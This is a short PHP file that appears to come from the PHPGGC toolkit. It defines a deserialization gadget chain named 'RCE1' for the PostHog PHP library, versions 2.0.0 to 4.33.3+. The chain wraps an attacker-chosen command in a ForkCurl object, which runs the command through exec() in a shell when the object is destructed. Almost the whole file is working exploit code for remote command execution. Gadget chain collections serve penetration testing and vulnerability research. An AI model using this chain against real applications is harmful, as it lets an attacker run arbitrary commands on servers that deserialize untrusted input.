<?php

namespace GadgetChain\PostHog;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '2.0.0 <= 4.33.3+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through exec() in a POSIX shell and its output is not returned. It runs once, no exception is thrown and no request is sent.';

    public function generate(array $parameters)
    {
        return new \PostHog\Consumer\ForkCurl($parameters['command']);
    }
}
